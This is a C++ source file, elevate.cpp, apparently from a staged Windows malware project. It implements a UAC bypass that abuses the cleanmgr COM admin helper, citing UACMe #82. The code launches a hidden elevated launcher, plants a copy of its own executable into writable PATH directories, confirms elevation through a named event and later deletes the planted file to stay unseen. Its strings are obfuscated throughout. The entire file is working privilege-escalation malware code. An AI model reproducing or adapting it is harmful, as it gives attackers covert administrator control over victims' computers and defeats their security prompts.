#include "rbh_shared.h"

// elevate.cpp — current elevation path for Stage 1.
// cleanmgr COM helper + PlantStub copy. Same route as the legacy chain,
// unchanged logic. File mode copies self; mapped mode (binder) writes the
// Stage 1 PE bytes the stub handed us via PlantFromMemory.

#include <objbase.h>
#include <shellapi.h>
#include <tlhelp32.h>

#include <cwchar>

namespace {

constexpr GUID kLauncherClass = {
    0xA7246883, 0x0625, 0x4321, {0x94, 0xD2, 0xA9, 0xB1, 0x21, 0xE7, 0xE6, 0x3A}
};
constexpr GUID kAdminHelperIid = {
    0x568B3205, 0x1D4C, 0x4C0D, {0x8C, 0xEA, 0x9A, 0x36, 0x0F, 0x67, 0xF1, 0x07}
};
constexpr GUID kUnknownIid = {
    0x00000000, 0x0000, 0x0000, {0xC0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x46}
};

using FnQueryInterface = HRESULT (STDMETHODCALLTYPE*)(void*, REFIID, void**);
using FnAddRef = ULONG (STDMETHODCALLTYPE*)(void*);
using FnRelease = ULONG (STDMETHODCALLTYPE*)(void*);
using FnCreateHelper = HRESULT (STDMETHODCALLTYPE*)(void*, void**);
using FnInitialize = HRESULT (STDMETHODCALLTYPE*)(void*, LPCWSTR);
using FnGetCount = HRESULT (STDMETHODCALLTYPE*)(void*, ULONGLONG*);
using FnGetGuid = HRESULT (STDMETHODCALLTYPE*)(void*, ULONGLONG, LPWSTR*);
using FnGetString = HRESULT (STDMETHODCALLTYPE*)(void*, ULONGLONG, LPWSTR*);
using FnGetAutorun = HRESULT (STDMETHODCALLTYPE*)(void*, ULONGLONG, BOOL*);
using FnScan = HRESULT (STDMETHODCALLTYPE*)(void*, ULONGLONG, ULONGLONG*);
using FnPurge = HRESULT (STDMETHODCALLTYPE*)(void*, ULONGLONG, ULONGLONG);

struct UnknownVtbl {
    FnQueryInterface QueryInterface;
    FnAddRef AddRef;
    FnRelease Release;
};

struct AdminHelperVtbl {
    FnQueryInterface QueryInterface;
    FnAddRef AddRef;
    FnRelease Release;
    FnCreateHelper CreateHelper;
};

struct CleanmgrHelperVtbl {
    FnQueryInterface QueryInterface;
    FnAddRef AddRef;
    FnRelease Release;
    FnInitialize Initialize;
    FnGetCount GetCount;
    FnGetGuid GetGuid;
    FnGetString GetDisplayName;
    FnGetString GetPluginSubKeyName;
    FnGetString GetDescription;
    FnGetAutorun GetAutorun;
    FnScan Scan;
    FnPurge Purge;
};

bool IsAsciiToken(const WCHAR* value) {
    if (!value || value[0] == L'\0') return false;
    for (const WCHAR* p = value; *p; ++p) {
        if (*p < 0x20 || *p > 0x7E) return false;
    }
    return true;
}

bool ProcessRunning(const WCHAR* name) {
    HANDLE snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snapshot == INVALID_HANDLE_VALUE) return false;

    PROCESSENTRY32W entry {};
    entry.dwSize = sizeof(entry);
    bool found = false;
    for (BOOL ok = Process32FirstW(snapshot, &entry); ok;
         ok = Process32NextW(snapshot, &entry)) {
        if (_wcsicmp(entry.szExeFile, name) == 0) {
            found = true;
            break;
        }
    }

    CloseHandle(snapshot);
    return found;
}

bool EnsureLauncher(const WCHAR* name) {
    if (ProcessRunning(name)) return true;

    WCHAR systemDir[MAX_PATH_LEN] = {0};
    WCHAR launcher[MAX_PATH_LEN + 64] = {0};
    WCHAR parameters[64] = {0};
    WCHAR verb[16] = {0};

    if (!GetSystemDirectoryW(systemDir, MAX_PATH_LEN)) return false;
    if (swprintf_s(launcher, MAX_PATH_LEN + 64, L"%s\\%s", systemDir, name) <= 0) return false;
    DWORD launcherAttributes = GetFileAttributesW(launcher);
    if (launcherAttributes == INVALID_FILE_ATTRIBUTES ||
        (launcherAttributes & FILE_ATTRIBUTE_DIRECTORY) != 0) {
        return false;
    }

    StreamDecodeWide(kCleanmgrAdminHelper, sizeof(kCleanmgrAdminHelper), parameters, 64);
    StreamDecodeWide(kRunasVerb, sizeof(kRunasVerb), verb, 16);
    if (!IsAsciiToken(name) || !IsAsciiToken(parameters) || !IsAsciiToken(verb)) return false;

    SHELLEXECUTEINFOW info {};
    info.cbSize = sizeof(info);
    info.lpVerb = verb;
    info.lpFile = launcher;
    info.lpParameters = parameters;
    info.nShow = SW_HIDE;
    info.fMask = SEE_MASK_NOCLOSEPROCESS | SEE_MASK_FLAG_NO_UI;

    if (!ShellExecuteExW(&info)) return false;
    if (info.hProcess) {
        // UACMe #82 waits for the COM server to fully initialise before the
        // activation; a zero timeout here races CoCreateInstance.
        WaitForInputIdle(info.hProcess, 30000);
        SessionSleep(2000);
        CloseHandle(info.hProcess);
    }
    SessionYield();
    return true;
}

bool IsUsablePathDirectory(const WCHAR* directory) {
    if (!IsAsciiToken(directory)) return false;
    if (directory[1] == L':' && directory[2] == L'\\') return true;
    return directory[0] == L'\\' && directory[1] == L'\\';
}

bool NormalizePathEntry(WCHAR* destination, size_t destinationChars,
                        const WCHAR* source, size_t sourceChars) {
    size_t start = 0;
    size_t end = sourceChars;
    while (start < end && (source[start] == L' ' || source[start] == L'"')) ++start;
    while (end > start && (source[end - 1] == L' ' || source[end - 1] == L'"')) --end;

    size_t length = end - start;
    if (length == 0 || length + 1 > destinationChars) return false;
    std::memcpy(destination, source + start, length * sizeof(WCHAR));
    destination[length] = L'\0';
    return true;
}

// SHA-256 over a memory buffer — needed because mapped-mode Stage 1 has no
// on-disk image to hash.
bool BufferSha256(const BYTE* data, SIZE_T size, BYTE out[32]) {
    if (!data || !size || !out) return false;
    HCRYPTPROV provider = 0;
    HCRYPTHASH hash = 0;
    bool ok = false;
    if (CryptAcquireContextW(&provider, NULL, NULL, PROV_RSA_AES, CRYPT_VERIFYCONTEXT) &&
        CryptCreateHash(provider, CALG_SHA_256, 0, 0, &hash) &&
        CryptHashData(hash, data, (DWORD)size, 0)) {
        DWORD digestSize = 32;
        ok = CryptGetHashParam(hash, HP_HASHVAL, out, &digestSize, 0) && digestSize == 32;
    }
    if (hash) CryptDestroyHash(hash);
    if (provider) CryptReleaseContext(provider, 0);
    return ok;
}

bool WriteStubCandidate(const BYTE* imageBytes, SIZE_T imageBytesCount,
                        const BYTE* selfDigest,
                        const WCHAR* candidate, bool& createdHere) {
    DWORD attributes = GetFileAttributesW(candidate);
    if (attributes != INVALID_FILE_ATTRIBUTES) {
        if (attributes & FILE_ATTRIBUTE_DIRECTORY) return false;
        BYTE existingDigest[32] = {0};
        if (!GetFileSha256(candidate, existingDigest) ||
            std::memcmp(existingDigest, selfDigest, sizeof(existingDigest)) != 0) {
            return false;
        }
        createdHere = false;
        return true;
    }

    HANDLE file = CreateFileW(candidate, GENERIC_WRITE, 0, NULL,
                              CREATE_NEW, FILE_ATTRIBUTE_NORMAL, NULL);
    if (file == INVALID_HANDLE_VALUE) {
        attributes = GetFileAttributesW(candidate);
        if (attributes == INVALID_FILE_ATTRIBUTES ||
            (attributes & FILE_ATTRIBUTE_DIRECTORY) != 0) {
            return false;
        }
        BYTE existingDigest[32] = {0};
        if (!GetFileSha256(candidate, existingDigest) ||
            std::memcmp(existingDigest, selfDigest, sizeof(existingDigest)) != 0) {
            return false;
        }
        createdHere = false;
        return true;
    }

    DWORD written = 0;
    bool wrote = WriteFile(file, imageBytes, (DWORD)imageBytesCount, &written, NULL) != FALSE &&
                 written == imageBytesCount;
    CloseHandle(file);
    if (!wrote) {
        DeleteFileW(candidate);
        return false;
    }

    BYTE copiedDigest[32] = {0};
    if (!GetFileSha256(candidate, copiedDigest) ||
        std::memcmp(copiedDigest, selfDigest, sizeof(copiedDigest)) != 0) {
        DeleteFileW(candidate);
        return false;
    }

    createdHere = true;
    return true;
}

// Shared path-directory planting logic. imageBytes/selfDigest describe the
// bytes to plant — either self on disk (file mode) or the Stage 1 PE in
// memory (mapped mode).
bool PlantToPathDirectory(const WCHAR* executableName, const BYTE* imageBytes,
                          SIZE_T imageBytesCount, const BYTE* selfDigest,
                          WCHAR* target, size_t targetChars, bool& createdHere) {
    WCHAR pathName[8] = {0};
    StreamDecodeWide(kPathEnv, sizeof(kPathEnv), pathName, 8);
    if (pathName[0] == L'\0') return false;

    DWORD required = GetEnvironmentVariableW(pathName, NULL, 0);
    if (required <= 1 || required > 32768) return false;

    std::vector<WCHAR> environment(required);
    if (GetEnvironmentVariableW(pathName, environment.data(), required) == 0) return false;

    const WCHAR* cursor = environment.data();
    const WCHAR* end = environment.data() + required;
    while (cursor < end) {
        const WCHAR* separator = wcschr(cursor, L';');
        if (!separator) separator = end;
        size_t entryChars = static_cast<size_t>(separator - cursor);

        WCHAR directory[MAX_PATH_LEN] = {0};
        if (NormalizePathEntry(directory, MAX_PATH_LEN, cursor, entryChars) &&
            IsUsablePathDirectory(directory)) {
            WCHAR candidate[MAX_PATH_LEN] = {0};
            if (swprintf_s(candidate, MAX_PATH_LEN, L"%s\\%s",
                           directory, executableName) > 0) {
                bool created = false;
                if (WriteStubCandidate(imageBytes, imageBytesCount, selfDigest,
                                       candidate, created)) {
                    if (wcscpy_s(target, targetChars, candidate) == 0) {
                        createdHere = created;
                        return true;
                    }
                    if (created) DeleteFileW(candidate);
                }
            }
        }

        if (separator == end || *separator == L'\0') break;
        cursor = separator + 1;
    }

    return false;
}

bool InvokeAdminHelper(const WCHAR* volume) {
    HRESULT initResult = CoInitializeEx(NULL, COINIT_MULTITHREADED);
    if (FAILED(initResult) && initResult != RPC_E_CHANGED_MODE) return false;
    bool initialized = SUCCEEDED(initResult);

    void* unknown = NULL;
    void* adminHelper = NULL;
    void* cleanmgrHelper = NULL;
    bool purged = false;

    do {
        HRESULT hr = CoCreateInstance(kLauncherClass, NULL, CLSCTX_LOCAL_SERVER,
                                      kUnknownIid, &unknown);
        if (FAILED(hr) || !unknown) break;

        auto* unknownVtbl = reinterpret_cast<UnknownVtbl*>(
            *reinterpret_cast<void***>(unknown));
        hr = unknownVtbl->QueryInterface(unknown, kAdminHelperIid, &adminHelper);
        unknownVtbl->Release(unknown);
        unknown = NULL;
        if (FAILED(hr) || !adminHelper) break;

        auto* adminVtbl = reinterpret_cast<AdminHelperVtbl*>(
            *reinterpret_cast<void***>(adminHelper));
        hr = adminVtbl->CreateHelper(adminHelper, &cleanmgrHelper);
        if (FAILED(hr) || !cleanmgrHelper) break;

        auto* helperVtbl = reinterpret_cast<CleanmgrHelperVtbl*>(
            *reinterpret_cast<void***>(cleanmgrHelper));
        hr = helperVtbl->Initialize(cleanmgrHelper, volume);
        if (SUCCEEDED(hr)) {
            ULONGLONG count = 0;
            hr = helperVtbl->GetCount(cleanmgrHelper, &count);
            if (SUCCEEDED(hr) && count > 0) {
                hr = helperVtbl->Purge(cleanmgrHelper, 0, 0);
                purged = SUCCEEDED(hr);
            }
        }
    } while (false);

    if (cleanmgrHelper) {
        auto* vtbl = reinterpret_cast<UnknownVtbl*>(
            *reinterpret_cast<void***>(cleanmgrHelper));
        vtbl->Release(cleanmgrHelper);
    }
    if (adminHelper) {
        auto* vtbl = reinterpret_cast<UnknownVtbl*>(
            *reinterpret_cast<void***>(adminHelper));
        vtbl->Release(adminHelper);
    }
    if (unknown) {
        auto* vtbl = reinterpret_cast<UnknownVtbl*>(
            *reinterpret_cast<void***>(unknown));
        vtbl->Release(unknown);
    }
    if (initialized) CoUninitialize();

    return purged;
}

}  // namespace

// Hand-off confirmation. cleanmgr's COM purge can report success while the
// elevated copy never starts (or starts late), so the unelevated parent waits
// on a named event that the elevated child signals as soon as it is running
// with an admin token. Same Global-then-Local fallback as the guardian's
// ready event: an unelevated process may not be allowed to create Global\
// objects, but the elevated child can always signal them.
HANDLE CreateElevationReadyEvent() {
    WCHAR globalPrefix[128] = {0};
    WCHAR localPrefix[128] = {0};
    WCHAR name[192] = {0};
    StreamDecodeWide(kReadyGlobalPrefix, sizeof(kReadyGlobalPrefix), globalPrefix, 128);
    StreamDecodeWide(kReadyLocalPrefix, sizeof(kReadyLocalPrefix), localPrefix, 128);

    if (globalPrefix[0] &&
        swprintf_s(name, 192, L"%s%s-elev", globalPrefix, g_cfg.volumeSerial) > 0) {
        HANDLE handle = CreateEventW(NULL, TRUE, FALSE, name);
        if (handle) return handle;
    }
    if (localPrefix[0] &&
        swprintf_s(name, 192, L"%s%s-elev", localPrefix, g_cfg.volumeSerial) > 0) {
        return CreateEventW(NULL, TRUE, FALSE, name);
    }
    return NULL;
}

void SignalElevationReady() {
    WCHAR globalPrefix[128] = {0};
    WCHAR localPrefix[128] = {0};
    WCHAR name[192] = {0};
    StreamDecodeWide(kReadyGlobalPrefix, sizeof(kReadyGlobalPrefix), globalPrefix, 128);
    StreamDecodeWide(kReadyLocalPrefix, sizeof(kReadyLocalPrefix), localPrefix, 128);

    HANDLE handle = NULL;
    if (globalPrefix[0] &&
        swprintf_s(name, 192, L"%s%s-elev", globalPrefix, g_cfg.volumeSerial) > 0) {
        handle = OpenEventW(EVENT_MODIFY_STATE, FALSE, name);
    }
    if (!handle && localPrefix[0] &&
        swprintf_s(name, 192, L"%s%s-elev", localPrefix, g_cfg.volumeSerial) > 0) {
        handle = OpenEventW(EVENT_MODIFY_STATE, FALSE, name);
    }
    if (handle) {
        SetEvent(handle);
        CloseHandle(handle);
    }
}
// Removes the elevation plant from its PATH directory. Stage 2 runs after the
// hand-off completed, so the planted copy is dead weight (and a visible one).
// Guard is the exact decoded name - nothing else is ever touched.
bool RemoveElevationPlant() {
    WCHAR executableName[32] = {0};
    WCHAR pathName[8] = {0};
    StreamDecodeWide(kActiveExe, sizeof(kActiveExe), executableName, 32);
    StreamDecodeWide(kPathEnv, sizeof(kPathEnv), pathName, 8);
    if (!executableName[0] || !pathName[0]) return false;

    DWORD required = GetEnvironmentVariableW(pathName, NULL, 0);
    if (required <= 1 || required > 32768) return false;
    std::vector<WCHAR> environment(required);
    if (GetEnvironmentVariableW(pathName, environment.data(), required) == 0) return false;

    bool removed = false;
    const WCHAR* cursor = environment.data();
    const WCHAR* end = environment.data() + required;
    while (cursor < end) {
        const WCHAR* separator = wcschr(cursor, L';');
        if (!separator) separator = end;
        size_t entryChars = static_cast<size_t>(separator - cursor);

        WCHAR directory[MAX_PATH_LEN] = {0};
        if (NormalizePathEntry(directory, MAX_PATH_LEN, cursor, entryChars) &&
            IsUsablePathDirectory(directory)) {
            WCHAR candidate[MAX_PATH_LEN] = {0};
            if (swprintf_s(candidate, MAX_PATH_LEN, L"%s\\%s",
                           directory, executableName) > 0 &&
                GetFileAttributesW(candidate) != INVALID_FILE_ATTRIBUTES &&
                DeleteFileW(candidate)) {
                removed = true;
            }
        }

        if (separator == end || *separator == L'\0') break;
        cursor = separator + 1;
    }
    return removed;
}
bool PlantFromMemory(const BYTE* pe, SIZE_T cb, const WCHAR* volume) {
    if (!pe || !cb || !volume) return false;

    WCHAR executableName[32] = {0};
    StreamDecodeWide(kActiveExe, sizeof(kActiveExe), executableName, 32);
    if (!IsAsciiToken(executableName)) return false;

    BYTE digest[32] = {0};
    if (!BufferSha256(pe, cb, digest)) return false;

    WCHAR planted[MAX_PATH_LEN] = {0};
    bool createdHere = false;
    if (!PlantToPathDirectory(executableName, pe, cb, digest,
                              planted, MAX_PATH_LEN, createdHere)) {
        return false;
    }
    if (GetFileAttributesW(planted) == INVALID_FILE_ATTRIBUTES) return false;

    WCHAR cleanVolume[8] = {0};
    if (wcscpy_s(cleanVolume, volume) != 0) {
        if (createdHere) DeleteFileW(planted);
        return false;
    }
    size_t volumeChars = wcslen(cleanVolume);
    if (volumeChars > 0 && cleanVolume[volumeChars - 1] == L'\\') {
        cleanVolume[volumeChars - 1] = L'\0';
    }

    // Trust the child's signal, not COM's return value: the purge can report
    // success while nothing elevated ever starts.
    HANDLE ready = CreateElevationReadyEvent();
    bool launched = InvokeAdminHelper(cleanVolume);
    bool started = launched && ready &&
                   WaitForSingleObject(ready, 15000) == WAIT_OBJECT_0;
    SafeCloseHandle(ready);
    // On success the plant is left in place: the child may still be starting,
    // and stage 2 removes the file once the install is complete.
    if (!started && createdHere) DeleteFileW(planted);
    return started;
}

bool TryPrivilegedLaunch() {
    if (IsAdmin()) return false;

    WCHAR launcherName[64] = {0};
    WCHAR executableName[32] = {0};
    StreamDecodeWide(kSystemSettingsAdminFlows, sizeof(kSystemSettingsAdminFlows),
                  launcherName, 64);
    StreamDecodeWide(kActiveExe, sizeof(kActiveExe), executableName, 32);
    if (!IsAsciiToken(launcherName) || !IsAsciiToken(executableName)) return false;

    if (!EnsureLauncher(launcherName)) return false;

    // File mode: read self from disk and plant through the same shared path.
    // Self is the stage1 EXE (the .bin was converted from this exact image),
    // so the planted copy is byte-identical and the elevated child re-runs
    // Stage 1 natively.
    WCHAR self[MAX_PATH_LEN] = {0};
    if (!GetModuleFileNameW(NULL, self, MAX_PATH_LEN)) return false;
    HANDLE file = CreateFileW(self, GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE,
                              NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (file == INVALID_HANDLE_VALUE) return false;

    LARGE_INTEGER fileSize;
    std::vector<BYTE> imageBytes;
    bool ok = GetFileSizeEx(file, &fileSize) &&
              fileSize.QuadPart > 0 && fileSize.QuadPart <= 64 * 1024 * 1024;
    if (ok) {
        imageBytes.resize((SIZE_T)fileSize.QuadPart);
        DWORD total = 0;
        DWORD read = 0;
        while (ok && total < imageBytes.size()) {
            DWORD want = (DWORD)(imageBytes.size() - total);
            if (!ReadFile(file, imageBytes.data() + total, want, &read, NULL) || read == 0) {
                ok = false;
                break;
            }
            total += read;
        }
        if (total != imageBytes.size()) ok = false;
    }
    CloseHandle(file);
    if (!ok) return false;

    return PlantFromMemory(imageBytes.data(), imageBytes.size(), g_cfg.systemDrive);
}
